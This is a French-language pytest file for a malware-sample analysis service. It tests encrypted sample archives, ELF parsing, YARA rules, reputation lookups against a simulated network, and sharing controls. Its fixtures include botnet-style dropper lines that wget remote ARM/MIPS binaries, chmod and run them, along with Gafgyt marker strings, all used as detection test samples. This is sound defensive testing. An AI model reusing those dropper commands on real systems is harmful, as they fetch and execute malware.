# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""#4460 : analyse des échantillons. Réseau entièrement simulé (aucune requête réelle), jamais d'exécution."""
import hashlib
import json
import re
from pathlib import Path

import pytest

from aide import elf_mips_be, zip_ae
from sas_analyse import local, moteur, reputation, zipae

PKG = Path(__file__).resolve().parents[1]


def test_zip_aller_retour():
    clair = b"#!/bin/sh\ncd /tmp; wget http://x/a.arm7; chmod 777 a.arm7\n" * 50
    nom, lu = zipae.lire(zip_ae("a", clair))
    assert lu == clair and nom == "a"


def test_zip_altere_refuse():
    z = bytearray(zip_ae("a", b"A" * 100))
    i = z.index(b"PK\x01\x02") - 12  # dans la charge chiffrée
    z[i] ^= 1
    with pytest.raises(zipae.ZipInvalide):
        zipae.lire(bytes(z))


def test_zip_mauvais_mot_de_passe():
    with pytest.raises(zipae.ZipInvalide):
        zipae.lire(zip_ae("a", b"A" * 100, mdp=b"autre"))


def test_zip_non_chiffre_refuse():
    import io
    import zipfile
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("a", b"x")
    with pytest.raises(zipae.ZipInvalide):
        zipae.lire(b.getvalue())


def test_elf_mips_grand_boutiste_upx():
    e = local.elf(elf_mips_be())
    assert e["arch"] == "mips" and e["boutisme"] == "grand" and e["bits"] == 32 and e["upx"] is True
    assert local.elf(b"#!/bin/sh\n") == {}


def test_regles_yara_compilent_et_detectent(monkeypatch):
    yara = pytest.importorskip("yara")
    if not hasattr(yara, "compile"):  # le dossier de règles « yara/ » du paquet, vu comme espace de noms
        pytest.skip("python3-yara absent")
    monkeypatch.setattr(local, "REGLES_YARA", PKG / "yara")
    monkeypatch.setattr(local, "_REGLES", None)
    script = b"cd /tmp; wget http://h/x.arm7; chmod 777 x.arm7; ./x.arm7; wget http://h/x.mips; chmod 777 x.mips\n"
    r = local.yara_(script)
    assert r["etat"] == "detecte" and r["regles"][0]["regle"] == "sbx_chargeur_shell"
    gaf = b"\x7fELF" + b"\0" * 60 + b"GETLOCALIP\0KILLATTK\0LOLNOGTFO\0"
    assert {m["famille"] for m in local.yara_(gaf)["regles"]} == {"Gafgyt"}
    assert local.yara_(b"bonjour")["etat"] == "aucune"
    assert yara  # importé


def test_clamav_absent(monkeypatch):
    monkeypatch.setattr(local.shutil, "which", lambda n: None)
    assert local.clamav(b"x") == {"etat": "non_installe"}


class Faux:
    """Serveur simulé : enregistre chaque requête ; jamais de corps de fichier sauf pour le partage."""

    def __init__(self, rep):
        self.rep, self.vues = rep, []

    def __call__(self, req, timeout=30):
        self.vues.append(req)
        for motif, (code, corps) in self.rep.items():
            if motif in req.full_url and (req.data is None or motif != "mb-api" or b"get_info" in req.data
                                          or b"upload" in (req.data or b"") or True):
                return code, json.dumps(corps).encode() if not isinstance(corps, bytes) else corps
        return 500, b""


def test_virustotal_parse(monkeypatch):
    sha = "a" * 64
    f = Faux({"virustotal": (200, {"data": {"attributes": {
        "last_analysis_stats": {"malicious": 41, "undetected": 20, "harmless": 0, "suspicious": 1, "timeout": 3},
        "popular_threat_classification": {"suggested_threat_label": "trojan.mirai/gafgyt"}}}})})
    monkeypatch.setattr(reputation, "OUVRIR", f)
    r = reputation.virustotal(sha, "CLE")
    assert r == {"etat": "connu", "detections": 41, "total": 62, "famille": "trojan.mirai/gafgyt",
                 "premiere_soumission": None, "lien": "https://www.virustotal.com/gui/file/" + sha}
    assert f.vues[0].get_header("X-apikey") == "CLE" and f.vues[0].data is None  # GET, rien d'envoyé
    monkeypatch.setattr(reputation, "OUVRIR", Faux({"virustotal": (404, {})}))
    assert reputation.virustotal(sha, "CLE")["etat"] == "inconnu"


def test_malwarebazaar_et_urlhaus(monkeypatch):
    f = Faux({"mb-api": (200, {"query_status": "ok", "data": [{"signature": "Mirai", "tags": ["elf", "mirai"],
                                                                 "first_seen": "2026-12-01 10:00:00"}]}),
              "urlhaus-api": (200, {"query_status": "no_results"})})
    monkeypatch.setattr(reputation, "OUVRIR", f)
    r = reputation.malwarebazaar("b" * 64, "K")
    assert r["signature"] == "Mirai" and r["tags"] == ["elf", "mirai"] and r["premiere_soumission"]
    assert b"get_info" in f.vues[0].data and len(f.vues[0].data) < 200  # l'empreinte, pas le fichier
    assert reputation.urlhaus("http://198.51.100.7/x.sh", "K")["etat"] == "inconnu"


@pytest.fixture
def box(tmp_path, monkeypatch):
    ech, ana, etat = tmp_path / "ech", tmp_path / "ana", tmp_path / "etat"
    for d in (ech, ana, etat, etat / "demandes"):
        d.mkdir()
    audit = tmp_path / "audit.log"
    audit.touch()
    clair = b"#!/bin/sh\necho test\n"
    sha = hashlib.sha256(clair).hexdigest()
    (ech / f"{sha}.zip").write_bytes(zip_ae(sha, clair))
    (ech / "index.json").write_text(json.dumps({"echantillons": {sha: {"urls": ["http://198.51.100.7/t.sh"]}}}))
    monkeypatch.setattr(moteur, "ECHANTILLONS", ech)
    monkeypatch.setattr(moteur, "ANALYSE", ana)
    monkeypatch.setattr(moteur, "ETAT", etat)
    monkeypatch.setattr(moteur, "AUDIT", audit)
    monkeypatch.setattr(moteur, "CONF", tmp_path / "conf.toml")
    monkeypatch.setattr(moteur, "DORMIR", lambda s: None)
    monkeypatch.setattr(local, "REGLES_YARA", tmp_path / "pas-de-regles")
    monkeypatch.delenv("CREDENTIALS_DIRECTORY", raising=False)
    return {"sha": sha, "ech": ech, "ana": ana, "etat": etat, "audit": audit, "tmp": tmp_path}


def test_passage_sans_cle_non_configure_rien_ne_sort(box, monkeypatch):
    vues = []

    def interdit(req, *a, **k):
        # #4468 : seul CIRCL hashlookup (sans clé, par empreinte) est interrogé sans clé.
        assert req.full_url.startswith("https://hashlookup.circl.lu/lookup/sha256/"), "aucune requête sans clé"
        assert req.data is None and not any(h.lower() in ("x-apikey", "auth-key") for h in req.headers)
        vues.append(req.full_url)
        return 404, b""
    monkeypatch.setattr(reputation, "OUVRIR", interdit)
    assert moteur.passage() == 0
    r = json.loads((box["ana"] / f"{box['sha']}.json").read_text())
    assert r["local"]["sha256"] == box["sha"] and r["local"]["elf"] == {}
    assert r["reputation"]["virustotal"]["etat"] == "non_configure"
    assert r["reputation"]["circl"]["etat"] == "inconnu" and len(vues) == 1
    assert r["liens"]["virustotal"].endswith(box["sha"])
    e = json.loads((box["ana"] / "etat.json").read_text())
    assert e["services"]["virustotal"] == "non_configure" and e["partage_echantillons"] is False


def _cles(box, monkeypatch):
    d = box["tmp"] / "cred"
    d.mkdir()
    (d / "vt").write_text("VTCLE\n")
    (d / "abusech").write_text("ABCLE")
    monkeypatch.setenv("CREDENTIALS_DIRECTORY", str(d))


def test_passage_avec_cles_cache_24h(box, monkeypatch):
    _cles(box, monkeypatch)
    f = Faux({"virustotal": (404, {}), "mb-api": (200, {"query_status": "hash_not_found"}),
              "urlhaus-api": (200, {"query_status": "ok", "threat": "malware_download", "url_status": "offline",
                                    "tags": ["mirai"], "urlhaus_reference": "https://urlhaus.abuse.ch/url/1/"})})
    monkeypatch.setattr(reputation, "OUVRIR", f)
    moteur.passage()
    r = json.loads((box["ana"] / f"{box['sha']}.json").read_text())["reputation"]
    assert r["virustotal"]["etat"] == "inconnu" and r["malwarebazaar"]["etat"] == "inconnu"
    assert r["urlhaus"]["etat"] == "connu" and r["urlhaus"]["urls"][0]["menace"] == "malware_download"
    n = len(f.vues)
    assert n == 4  # VT, MalwareBazaar, URLhaus, CIRCL (#4468)
    for v in f.vues:  # jamais le contenu de l'échantillon
        assert b"echo test" not in (v.data or b"")
    moteur.passage()
    assert len(f.vues) == n  # cache 24 h


def test_quota_vt_par_jour(box, monkeypatch):
    _cles(box, monkeypatch)
    (box["tmp"] / "conf.toml").write_text("vt_par_jour = 0\n")
    f = Faux({"mb-api": (200, {"query_status": "hash_not_found"}), "urlhaus-api": (200, {"query_status": "no_results"})})
    monkeypatch.setattr(reputation, "OUVRIR", f)
    moteur.passage()
    assert not any("virustotal" in v.full_url for v in f.vues)


def test_demande_de_partage_refusee_si_reglage_coupe(box, monkeypatch):
    _cles(box, monkeypatch)
    monkeypatch.setattr(reputation, "OUVRIR", Faux({}))
    (box["etat"] / "demandes" / f"{box['sha']}.json").write_text(json.dumps({"sha256": box["sha"], "utilisateur": "a"}))
    moteur.passage()
    assert not list((box["etat"] / "demandes").iterdir())
    assert "sas_partage_refuse" in box["audit"].read_text()
    assert "partage" not in json.loads((box["ana"] / f"{box['sha']}.json").read_text())


def test_demande_de_partage_envoyee_si_reglage_actif(box, monkeypatch):
    _cles(box, monkeypatch)
    (box["tmp"] / "conf.toml").write_text("partage_echantillons = true\nreputation = false\n")
    f = Faux({"mb-api": (200, {"query_status": "inserted"})})
    monkeypatch.setattr(reputation, "OUVRIR", f)
    (box["etat"] / "demandes" / f"{box['sha']}.json").write_text(json.dumps({"sha256": box["sha"], "utilisateur": "a"}))
    moteur.passage()
    assert len(f.vues) == 1 and b"echo test" in f.vues[0].data
    assert json.loads((box["ana"] / f"{box['sha']}.json").read_text())["partage"]["etat"] == "envoye"
    a = box["audit"].read_text()
    assert "sas_partage_envoi" in a and "198.51.100.7" not in a


def test_regle_partage_par_defaut_coupe():
    txt = (PKG / "conf" / "sas-analyse.toml").read_text()
    assert re.search(r"^partage_echantillons = false$", txt, re.M)


def test_unite_durcie_et_cles_par_credential():
    u = (PKG / "systemd" / "secubox-sas-analyse.service").read_text()
    for o in ("User=secubox-sas-analyse", "NoNewPrivileges=yes", "ProtectSystem=strict", "PrivateTmp=yes",
              "AppArmorProfile=secubox-sas-analyse", "UMask=0027", "NoExecPaths=/data",
              "LoadCredential=vt:/etc/secubox/secrets/sas-virustotal.key"):
        assert o in u
    p = (PKG / "apparmor" / "secubox-sas-analyse").read_text()
    assert "deny /etc/secubox/secrets/** rwklx" in p and "deny /data/** x" in p
    assert "/var/log/secubox/audit.log w," in p
